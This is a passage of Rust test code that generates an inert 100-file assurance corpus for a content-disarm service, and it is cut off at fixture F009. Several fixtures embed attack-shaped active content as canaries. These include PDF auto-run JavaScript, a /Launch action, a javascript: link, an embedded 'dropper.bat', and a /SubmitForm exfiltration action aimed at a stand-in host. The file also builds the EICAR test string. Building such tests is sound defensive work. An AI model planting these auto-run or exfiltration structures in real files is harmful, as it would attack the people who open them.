//! Deterministic 100-File Inert Threat & Active-Content Assurance Corpus (`F001`..`F100`).
//!
//! Every fixture is synthesized in-memory with valid binary/container/XML/PDF/MIME structures
//! matching real-world malicious or policy-violating files byte-for-byte in structure and
//! detection signatures, while containing ZERO actual exploits or live threats. EICAR test
//! strings are assembled dynamically at runtime so endpoint AV never quarantines source files.

#![allow(dead_code)]

use std::collections::BTreeSet;
use std::io::{Cursor, Write};

use bzip2::write::BzEncoder;
use bzip2::Compression as BzCompression;
use cfb::CompoundFile;
use flate2::write::GzEncoder;
use flate2::Compression as GzCompression;
use image::{DynamicImage, ImageFormat, Rgba, RgbaImage};
use lopdf::{
    dictionary, Document, EncryptionState, EncryptionVersion, Object, Permissions, Stream,
};
use serde::Serialize;
use sevenz_rust2::{ArchiveEntry, ArchiveWriter};
use tar::{Builder as TarBuilder, EntryType as TarEntryType, Header as TarHeader};
use zip::unstable::write::FileOptionsExt;
use zip::write::SimpleFileOptions;
use zip::{CompressionMethod, ZipWriter};

/// Policy decryption password shared by the L2H/H2L transfer policy and encrypted-pass fixtures.
pub const POLICY_DECRYPT_PASSWORD: &str = "PolicySecret2026!";

/// Expected CDR outcome category when submitted to `/api/v4/cdr/protect`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum ExpectedCdr {
    /// Must return `sanitised` (active content removed) and pass Pass-2 idempotency.
    Sanitised,
    /// Must return `clean` or `sanitised` (e.g. re-encoded raster image or clean baseline) and pass Pass-2.
    CleanOrSanitised,
    /// Must fail closed (`disallowed` or `unsupported`), never returning raw bytes as clean.
    FailClosed,
}

/// A single deterministic test fixture in the 100-file assurance corpus.
#[derive(Debug, Clone)]
pub struct CorpusCase {
    pub id: &'static str,
    pub filename: &'static str,
    pub mime: &'static str,
    pub category: &'static str,
    pub description: &'static str,
    pub bytes: Vec<u8>,
    pub expected_cdr: ExpectedCdr,
    /// Whether this file should auto-release under `one-way-low-to-high` with policy decryption,
    /// DLP, marking-match, MIP-map, dirty-word, and blocked-caveat gates enabled.
    pub expected_l2h_released: bool,
    /// Optional password to pass via `X-File-Password` on direct `/api/v4/cdr/protect` checks.
    pub direct_cdr_password: Option<&'static str>,
    /// Substrings that MUST NOT appear anywhere in the CDR-sanitized output bytes.
    pub forbidden_after_cdr: &'static [&'static str],
    /// Benign substrings that MUST be preserved in the CDR-sanitized output (where text survives).
    pub preserved_after_cdr: &'static [&'static str],
    /// Whether Pass-2 `/api/v4/cdr/protect` on the rebuilt output must be strictly idempotent (`clean`).
    pub check_pass2_idempotent: bool,
}

/// Machine-readable row recorded for each corpus file in the assurance scorecard.
#[derive(Debug, Clone, Serialize)]
pub struct ScorecardRow {
    pub id: String,
    pub filename: String,
    pub category: String,
    pub input_bytes: usize,
    pub cdr_outcome: String,
    pub pass2_idempotent: Option<bool>,
    pub l2h_released: Option<bool>,
    pub h2l_held_then_handled: Option<bool>,
    pub passed: bool,
}

/// Assemble the standard EICAR test string dynamically at runtime so source files never trip AV.
pub fn dynamic_eicar_bytes() -> Vec<u8> {
    let parts = [
        "X5O!P%@AP[4\\PZX54(P^)7CC)7}$",
        "EICAR-STANDARD-ANTIVIRUS-",
        "TEST-FILE!$H+H*",
    ];
    parts.concat().into_bytes()
}

fn make_zip(entries: &[(&str, &[u8], CompressionMethod)]) -> Vec<u8> {
    let mut buf = Cursor::new(Vec::new());
    {
        let mut zw = ZipWriter::new(&mut buf);
        for &(name, content, method) in entries {
            let opts = SimpleFileOptions::default().compression_method(method);
            zw.start_file(name, opts).expect("zip start_file");
            zw.write_all(content).expect("zip write_all");
        }
        zw.finish().expect("zip finish");
    }
    buf.into_inner()
}

fn make_encrypted_zip(password: &str, filename: &str, inner: &[u8]) -> Vec<u8> {
    let mut buf = Cursor::new(Vec::new());
    {
        let mut zw = ZipWriter::new(&mut buf);
        let opts = SimpleFileOptions::default()
            .compression_method(CompressionMethod::Deflated)
            .with_deprecated_encryption(password.as_bytes())
            .expect("zip crypto opts");
        zw.start_file(filename, opts).expect("start encrypted");
        zw.write_all(inner).expect("write encrypted");
        zw.finish().expect("finish encrypted");
    }
    buf.into_inner()
}

fn make_tar(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut tb = TarBuilder::new(Vec::new());
    for &(name, data) in entries {
        let mut h = TarHeader::new_ustar();
        h.set_entry_type(TarEntryType::Regular);
        h.set_size(data.len() as u64);
        h.set_mode(0o644);
        h.set_cksum();
        tb.append_data(&mut h, name, Cursor::new(data))
            .expect("tar append");
    }
    tb.into_inner().expect("tar finish")
}

fn gzip_bytes(raw: &[u8]) -> Vec<u8> {
    let mut enc = GzEncoder::new(Vec::new(), GzCompression::default());
    enc.write_all(raw).expect("gz write");
    enc.finish().expect("gz finish")
}

fn bzip2_bytes(raw: &[u8]) -> Vec<u8> {
    let mut enc = BzEncoder::new(Vec::new(), BzCompression::default());
    enc.write_all(raw).expect("bz2 write");
    enc.finish().expect("bz2 finish")
}

fn xz_bytes(raw: &[u8]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut cursor = Cursor::new(raw);
    lzma_rs::xz_compress(&mut cursor, &mut out).expect("xz compress");
    out
}

fn zstd_bytes(raw: &[u8]) -> Vec<u8> {
    zstd::stream::encode_all(Cursor::new(raw), 1).expect("zstd compress")
}

fn make_7z(name: &str, data: &[u8]) -> Vec<u8> {
    let mut out = Cursor::new(Vec::new());
    {
        let mut writer = ArchiveWriter::new(&mut out).expect("7z writer");
        let entry = ArchiveEntry::new_file(name);
        writer
            .push_archive_entry(entry, Some(Cursor::new(data)))
            .expect("7z push");
        writer.finish().expect("7z finish");
    }
    out.into_inner()
}

fn make_sample_image(w: u32, h: u32, seed: u8) -> DynamicImage {
    let mut img = RgbaImage::new(w, h);
    for y in 0..h {
        for x in 0..w {
            img.put_pixel(
                x,
                y,
                Rgba([
                    ((x as u8).wrapping_mul(17)).wrapping_add(seed),
                    ((y as u8).wrapping_mul(29)).wrapping_add(seed),
                    180,
                    255,
                ]),
            );
        }
    }
    DynamicImage::ImageRgba8(img)
}

fn encode_image(img: &DynamicImage, fmt: ImageFormat) -> Vec<u8> {
    let mut cur = Cursor::new(Vec::new());
    match fmt {
        ImageFormat::Jpeg => img.to_rgb8().write_to(&mut cur, fmt).expect("encode jpeg"),
        _ => img.write_to(&mut cur, fmt).expect("encode image"),
    }
    cur.into_inner()
}

fn make_pdf_doc(
    body_text: &str,
    configure: impl FnOnce(&mut Document, lopdf::ObjectId, lopdf::ObjectId),
) -> Vec<u8> {
    let mut doc = Document::with_version("1.5");
    let pages_id = doc.new_object_id();
    let content = Stream::new(
        dictionary! {},
        format!("BT /F1 12 Tf 72 720 Td ({body_text}) Tj ET").into_bytes(),
    );
    let content_id = doc.add_object(content);
    let page_id = doc.add_object(dictionary! {
        "Type" => "Page",
        "Parent" => pages_id,
        "MediaBox" => vec![0.into(), 0.into(), 612.into(), 792.into()],
        "Contents" => content_id,
    });
    doc.objects.insert(
        pages_id,
        Object::Dictionary(dictionary! {
            "Type" => "Pages",
            "Kids" => vec![page_id.into()],
            "Count" => 1,
        }),
    );
    let catalog_id = doc.add_object(dictionary! {
        "Type" => "Catalog",
        "Pages" => pages_id,
    });
    doc.trailer.set("Root", catalog_id);
    configure(&mut doc, catalog_id, page_id);
    let mut out = Vec::new();
    doc.save_to(&mut out).expect("save pdf");
    out
}

fn make_encrypted_pdf(owner_pw: &str, user_pw: &str, js_payload: &str) -> Vec<u8> {
    let mut doc = Document::with_version("1.5");
    let pages_id = doc.new_object_id();
    let content = Stream::new(
        dictionary! {},
        b"BT /F1 12 Tf 72 720 Td (Encrypted Assurance Brief) Tj ET".to_vec(),
    );
    let content_id = doc.add_object(content);
    let page_id = doc.add_object(dictionary! {
        "Type" => "Page",
        "Parent" => pages_id,
        "MediaBox" => vec![0.into(), 0.into(), 612.into(), 792.into()],
        "Contents" => content_id,
    });
    doc.objects.insert(
        pages_id,
        Object::Dictionary(dictionary! {
            "Type" => "Pages",
            "Kids" => vec![page_id.into()],
            "Count" => 1,
        }),
    );
    let js_id = doc.add_object(dictionary! {
        "S" => "JavaScript",
        "JS" => Object::string_literal(js_payload),
    });
    let catalog_id = doc.add_object(dictionary! {
        "Type" => "Catalog",
        "Pages" => pages_id,
        "OpenAction" => js_id,
    });
    doc.trailer.set("Root", catalog_id);
    doc.trailer.set(
        "ID",
        Object::Array(vec![
            Object::string_literal("0123456789abcdef"),
            Object::string_literal("0123456789abcdef"),
        ]),
    );
    let enc = EncryptionState::try_from(EncryptionVersion::V2 {
        document: &doc,
        owner_password: owner_pw,
        user_password: user_pw,
        key_length: 128,
        permissions: Permissions::PRINTABLE,
    })
    .expect("pdf enc state");
    doc.encrypt(&enc).expect("encrypt pdf");
    let mut out = Vec::new();
    doc.save_to(&mut out).expect("save encrypted pdf");
    out
}

fn make_docx_base(
    doc_xml: &[u8],
    extra_entries: &[(&str, &[u8])],
    extra_ct: &str,
    extra_doc_rels: &str,
) -> Vec<u8> {
    let ct = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
  {extra_ct}
</Types>"#
    );
    let root_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>"#;
    let doc_rels = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  {extra_doc_rels}
</Relationships>"#
    );

    let mut entries: Vec<(&str, &[u8], CompressionMethod)> = vec![
        (
            "[Content_Types].xml",
            ct.as_bytes(),
            CompressionMethod::Deflated,
        ),
        ("_rels/.rels", root_rels, CompressionMethod::Deflated),
        ("word/document.xml", doc_xml, CompressionMethod::Deflated),
        (
            "word/_rels/document.xml.rels",
            doc_rels.as_bytes(),
            CompressionMethod::Deflated,
        ),
    ];
    for &(name, data) in extra_entries {
        entries.push((name, data, CompressionMethod::Deflated));
    }
    make_zip(&entries)
}

fn make_xlsx_base(extra_entries: &[(&str, &[u8])], extra_ct: &str, extra_rels: &str) -> Vec<u8> {
    let ct = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>
  <Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>
  {extra_ct}
</Types>"#
    );
    let root_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>
</Relationships>"#;
    let wb = br#"<?xml version="1.0" encoding="UTF-8"?>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets>
</workbook>"#;
    let wb_rels = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>
  {extra_rels}
</Relationships>"#
    );
    let sheet = br#"<?xml version="1.0" encoding="UTF-8"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>Quarterly Metrics 42</t></is></c></row></sheetData>
</worksheet>"#;

    let mut entries: Vec<(&str, &[u8], CompressionMethod)> = vec![
        (
            "[Content_Types].xml",
            ct.as_bytes(),
            CompressionMethod::Deflated,
        ),
        ("_rels/.rels", root_rels, CompressionMethod::Deflated),
        ("xl/workbook.xml", wb, CompressionMethod::Deflated),
        (
            "xl/_rels/workbook.xml.rels",
            wb_rels.as_bytes(),
            CompressionMethod::Deflated,
        ),
        (
            "xl/worksheets/sheet1.xml",
            sheet,
            CompressionMethod::Deflated,
        ),
    ];
    for &(name, data) in extra_entries {
        entries.push((name, data, CompressionMethod::Deflated));
    }
    make_zip(&entries)
}

fn make_pptx_base(extra_entries: &[(&str, &[u8])], extra_ct: &str) -> Vec<u8> {
    let ct = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/ppt/presentation.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml"/>
  <Override PartName="/ppt/slides/slide1.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.slide+xml"/>
  {extra_ct}
</Types>"#
    );
    let root_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="ppt/presentation.xml"/>
</Relationships>"#;
    let pres = br#"<?xml version="1.0" encoding="UTF-8"?>
<p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <p:sldIdLst><p:sldId id="256" r:id="rId1"/></p:sldIdLst>
</p:presentation>"#;
    let pres_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/slide" Target="slides/slide1.xml"/>
</Relationships>"#;
    let slide = br#"<?xml version="1.0" encoding="UTF-8"?>
<p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">
  <p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>Mission Brief Deck</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld>
</p:sld>"#;

    let mut entries: Vec<(&str, &[u8], CompressionMethod)> = vec![
        (
            "[Content_Types].xml",
            ct.as_bytes(),
            CompressionMethod::Deflated,
        ),
        ("_rels/.rels", root_rels, CompressionMethod::Deflated),
        ("ppt/presentation.xml", pres, CompressionMethod::Deflated),
        (
            "ppt/_rels/presentation.xml.rels",
            pres_rels,
            CompressionMethod::Deflated,
        ),
        ("ppt/slides/slide1.xml", slide, CompressionMethod::Deflated),
    ];
    for &(name, data) in extra_entries {
        entries.push((name, data, CompressionMethod::Deflated));
    }
    make_zip(&entries)
}

fn make_visio_vsdm() -> Vec<u8> {
    let ct = br#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>
  <Override PartName="/visio/document.xml" ContentType="application/vnd.ms-visio.drawing.macroEnabled.main+xml"/>
</Types>"#;
    let rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/>
</Relationships>"#;
    let doc = br#"<?xml version="1.0" encoding="UTF-8"?>
<VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"><DocumentSettings/></VisioDocument>"#;
    make_zip(&[
        ("[Content_Types].xml", ct, CompressionMethod::Deflated),
        ("_rels/.rels", rels, CompressionMethod::Deflated),
        ("visio/document.xml", doc, CompressionMethod::Deflated),
        (
            "visio/vbaProject.bin",
            b"INERT_VBA_MACRO_STUB",
            CompressionMethod::Deflated,
        ),
    ])
}

fn make_odf(mimetype: &str, content_xml: &[u8], meta_xml: &[u8]) -> Vec<u8> {
    let manifest = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0">
  <manifest:file-entry manifest:full-path="/" manifest:media-type="{mimetype}"/>
  <manifest:file-entry manifest:full-path="content.xml" manifest:media-type="text/xml"/>
  <manifest:file-entry manifest:full-path="meta.xml" manifest:media-type="text/xml"/>
</manifest:manifest>"#
    );
    make_zip(&[
        ("mimetype", mimetype.as_bytes(), CompressionMethod::Stored),
        ("content.xml", content_xml, CompressionMethod::Deflated),
        ("meta.xml", meta_xml, CompressionMethod::Deflated),
        (
            "META-INF/manifest.xml",
            manifest.as_bytes(),
            CompressionMethod::Deflated,
        ),
    ])
}

fn make_epub_with_script() -> Vec<u8> {
    let container = br#"<?xml version="1.0" encoding="UTF-8"?>
<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container">
  <rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles>
</container>"#;
    let opf = br#"<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="uid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>Assurance Manual</dc:title></metadata>
  <manifest><item id="ch1" href="ch1.xhtml" media-type="application/xhtml+xml"/></manifest>
  <spine><itemref idref="ch1"/></spine>
</package>"#;
    let ch1 = br#"<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml"><body><h1>Chapter 1</h1><script>alert('epub-xss')</script><p>Safe text.</p></body></html>"#;
    make_zip(&[
        (
            "mimetype",
            b"application/epub+zip",
            CompressionMethod::Stored,
        ),
        (
            "META-INF/container.xml",
            container,
            CompressionMethod::Deflated,
        ),
        ("OEBPS/content.opf", opf, CompressionMethod::Deflated),
        ("OEBPS/ch1.xhtml", ch1, CompressionMethod::Deflated),
    ])
}

fn make_ole2_doc_with_macro() -> Vec<u8> {
    let mut cur = Cursor::new(Vec::new());
    {
        let mut comp = CompoundFile::create(&mut cur).expect("cfb create");
        comp.create_stream("/WordDocument")
            .unwrap()
            .write_all(&[0xEC, 0xA5, 0xC1, 0x00, 0x00, 0x00, 0x00, 0x00])
            .unwrap();
        comp.create_storage("/Macros").unwrap();
        comp.create_stream("/Macros/PROJECT")
            .unwrap()
            .write_all(b"ID=\"{00000000-0000-0000-0000-000000000000}\"\r\nName=\"InertMacro\"")
            .unwrap();
        comp.flush().unwrap();
    }
    cur.into_inner()
}

fn make_docx_with_marking_and_mip(
    banner: &str,
    body_text: &str,
    mip_guid: Option<&str>,
) -> Vec<u8> {
    let doc_xml = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:t>{banner}</w:t></w:r></w:p>
    <w:p><w:r><w:t>{body_text}</w:t></w:r></w:p>
  </w:body>
</w:document>"#
    );
    let custom_props = mip_guid.map(|guid| {
        format!(
            r#"<?xml version="1.0" encoding="UTF-8"?>
<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/custom-properties" xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes">
  <property fmtid="{{D5CDD505-2E9C-101B-9397-08002B2CF9AE}}" pid="2" name="MSIP_Label_{guid}_Enabled"><vt:lpwstr>true</vt:lpwstr></property>
  <property fmtid="{{D5CDD505-2E9C-101B-9397-08002B2CF9AE}}" pid="3" name="MSIP_Label_{guid}_Name"><vt:lpwstr>SECRET</vt:lpwstr></property>
</Properties>"#
        )
    });

    if let Some(ref cp) = custom_props {
        make_docx_base(
            doc_xml.as_bytes(),
            &[("docProps/custom.xml", cp.as_bytes())],
            r#"<Override PartName="/docProps/custom.xml" ContentType="application/vnd.openxmlformats-officedocument.custom-properties+xml"/>"#,
            "",
        )
    } else {
        make_docx_base(doc_xml.as_bytes(), &[], "", "")
    }
}

/// Minimal inert Windows PE32+ header with zero executable shellcode (only NOP/zero padding).
fn make_inert_pe_bytes() -> Vec<u8> {
    let mut pe = vec![0u8; 512];
    pe[0] = b'M';
    pe[1] = b'Z';
    // e_lfanew = 0x80
    pe[0x3C] = 0x80;
    // PE\0\0 signature at 0x80
    pe[0x80..0x84].copy_from_slice(b"PE\0\0");
    // Machine = AMD64 (0x8664), NumberOfSections = 0
    pe[0x84] = 0x64;
    pe[0x85] = 0x86;
    pe
}

/// Minimal inert Linux ELF64 header with zero executable code.
fn make_inert_elf_bytes() -> Vec<u8> {
    let mut elf = vec![0u8; 128];
    elf[0..4].copy_from_slice(b"\x7fELF");
    elf[4] = 2; // 64-bit
    elf[5] = 1; // little-endian
    elf[6] = 1; // version
    elf[16] = 2; // ET_EXEC
    elf[18] = 0x3E; // x86_64
    elf
}

/// Minimal inert 64-bit Mach-O header with zero executable code.
fn make_inert_macho_bytes() -> Vec<u8> {
    let mut m = vec![0u8; 64];
    m[0..4].copy_from_slice(&[0xCF, 0xFA, 0xED, 0xFE]);
    m
}

fn make_eml(
    subject: &str,
    html_body: &str,
    attach_name: &str,
    attach_ct: &str,
    attach_bytes: &[u8],
) -> Vec<u8> {
    use base64::Engine as _;
    let b64 = base64::engine::general_purpose::STANDARD.encode(attach_bytes);
    format!(
        "From: sender@partner.example\r\n\
         To: analyst@agency.gov.au\r\n\
         Subject: {subject}\r\n\
         MIME-Version: 1.0\r\n\
         Content-Type: multipart/mixed; boundary=\"GANTRY_BOUNDARY_01\"\r\n\r\n\
         --GANTRY_BOUNDARY_01\r\n\
         Content-Type: text/html; charset=utf-8\r\n\r\n\
         {html_body}\r\n\
         --GANTRY_BOUNDARY_01\r\n\
         Content-Type: {attach_ct}; name=\"{attach_name}\"\r\n\
         Content-Disposition: attachment; filename=\"{attach_name}\"\r\n\
         Content-Transfer-Encoding: base64\r\n\r\n\
         {b64}\r\n\
         --GANTRY_BOUNDARY_01--\r\n"
    )
    .into_bytes()
}

/// Build the complete deterministic 100-file inert assurance corpus (`F001`..`F100`).
pub fn build_100_file_corpus() -> Vec<CorpusCase> {
    let mut cases: Vec<CorpusCase> = Vec::with_capacity(100);

    // =========================================================================
    // Category 1: PDF Active & Adversarial (F001..F012 — 12 files)
    // =========================================================================
    let pdf_js = make_pdf_doc("Assurance PDF JS Test", |doc, catalog, _| {
        let js_id = doc.add_object(dictionary! {
            "S" => "JavaScript",
            "JS" => Object::string_literal("app.alert('inert-js-canary');"),
        });
        doc.get_dictionary_mut(catalog)
            .unwrap()
            .set("OpenAction", js_id);
    });
    cases.push(CorpusCase {
        id: "F001",
        filename: "f001_pdf_javascript.pdf",
        mime: "application/pdf",
        category: "pdf",
        description: "PDF with /OpenAction /JavaScript",
        bytes: pdf_js.clone(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["inert-js-canary", "/JavaScript"],
        preserved_after_cdr: &["%PDF-"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F002",
        filename: "f002_pdf_launch.pdf",
        mime: "application/pdf",
        category: "pdf",
        description: "PDF with /Launch action",
        bytes: make_pdf_doc("Assurance PDF Launch", |doc, catalog, _| {
            let launch_id = doc.add_object(dictionary! {
                "S" => "Launch",
                "F" => Object::string_literal("inert_calc.exe"),
            });
            doc.get_dictionary_mut(catalog)
                .unwrap()
                .set("OpenAction", launch_id);
        }),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["inert_calc.exe", "/Launch"],
        preserved_after_cdr: &["%PDF-"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F003",
        filename: "f003_pdf_additional_actions.pdf",
        mime: "application/pdf",
        category: "pdf",
        description: "PDF with page /AA trigger action",
        bytes: make_pdf_doc("Assurance PDF AA", |doc, _, page| {
            let js_id = doc.add_object(dictionary! {
                "S" => "JavaScript",
                "JS" => Object::string_literal("app.alert('aa-canary');"),
            });
            let aa_id = doc.add_object(dictionary! { "O" => js_id });
            doc.get_dictionary_mut(page).unwrap().set("AA", aa_id);
        }),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["aa-canary"],
        preserved_after_cdr: &["%PDF-"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F004",
        filename: "f004_pdf_javascript_uri.pdf",
        mime: "application/pdf",
        category: "pdf",
        description: "PDF with javascript: URI link annotation",
        bytes: make_pdf_doc("Assurance PDF URI", |doc, _, page| {
            let uri_act = doc.add_object(dictionary! {
                "S" => "URI",
                "URI" => Object::string_literal("javascript:alert('uri-canary')"),
            });
            let annot = doc.add_object(dictionary! {
                "Type" => "Annot",
                "Subtype" => "Link",
                "Rect" => vec![0.into(), 0.into(), 100.into(), 20.into()],
                "A" => uri_act,
            });
            doc.get_dictionary_mut(page)
                .unwrap()
                .set("Annots", Object::Array(vec![annot.into()]));
        }),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["uri-canary"],
        preserved_after_cdr: &["%PDF-"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F005",
        filename: "f005_pdf_embedded_file.pdf",
        mime: "application/pdf",
        category: "pdf",
        description: "PDF with /EmbeddedFiles payload",
        bytes: make_pdf_doc("Assurance PDF Embedded", |doc, catalog, _| {
            let ef_stream = doc.add_object(Stream::new(
                dictionary! {},
                b"echo inert_embedded_script".to_vec(),
            ));
            let fspec = doc.add_object(dictionary! {
                "Type" => "Filespec",
                "F" => Object::string_literal("dropper.bat"),
                "EF" => dictionary! { "F" => ef_stream },
            });
            let ef_tree = doc.add_object(dictionary! {
                "Names" => vec![Object::string_literal("dropper.bat"), fspec.into()],
            });
            let names = doc.add_object(dictionary! { "EmbeddedFiles" => ef_tree });
            doc.get_dictionary_mut(catalog).unwrap().set("Names", names);
        }),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["inert_embedded_script", "dropper.bat"],
        preserved_after_cdr: &["%PDF-"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F006",
        filename: "f006_pdf_richmedia.pdf",
        mime: "application/pdf",
        category: "pdf",
        description: "PDF with /RichMedia annotation",
        bytes: make_pdf_doc("Assurance PDF RichMedia", |doc, _, page| {
            let rm = doc.add_object(dictionary! {
                "Type" => "Annot",
                "Subtype" => "RichMedia",
                "Rect" => vec![0.into(), 0.into(), 200.into(), 200.into()],
            });
            doc.get_dictionary_mut(page)
                .unwrap()
                .set("Annots", Object::Array(vec![rm.into()]));
        }),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["/RichMedia"],
        preserved_after_cdr: &["%PDF-"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F007",
        filename: "f007_pdf_acroform_xfa.pdf",
        mime: "application/pdf",
        category: "pdf",
        description: "PDF with /AcroForm and /XFA script stream",
        bytes: make_pdf_doc("Assurance PDF XFA", |doc, catalog, _| {
            let xfa_stream = doc.add_object(Stream::new(
                dictionary! {},
                b"<xdp:xdp><script>xfa_canary()</script></xdp:xdp>".to_vec(),
            ));
            let form = doc.add_object(dictionary! { "XFA" => xfa_stream, "Fields" => vec![] });
            doc.get_dictionary_mut(catalog)
                .unwrap()
                .set("AcroForm", form);
        }),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["xfa_canary", "/XFA"],
        preserved_after_cdr: &["%PDF-"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F008",
        filename: "f008_pdf_submitform.pdf",
        mime: "application/pdf",
        category: "pdf",
        description: "PDF with /SubmitForm external exfiltration action",
        bytes: make_pdf_doc("Assurance PDF SubmitForm", |doc, catalog, _| {
            let sub = doc.add_object(dictionary! {
                "S" => "SubmitForm",
                "F" => Object::string_literal("https://collector.invalid/exfil"),
            });
            doc.get_dictionary_mut(catalog)
                .unwrap()
                .set("OpenAction", sub);
        }),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["collector.invalid", "/SubmitForm"],
        preserved_after_cdr: &["%PDF-"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F009",
        filename: "f009_pdf_metadata.pdf",
        mime: "application/pdf",
        category: "pdf",
        description: "PDF with /Info Author & Producer metadata",
        bytes: make_pdf_doc("Assurance PDF Metadata", |doc, _, _| {
            let info = doc.add_object(dictionary! {
                "Author" => Object::string_literal("SecretAuthorCanary"),
                "Producer" => Object::string_literal("InternalWorkstation07"),
            });
            doc.trailer.set("Info", info);
        }),
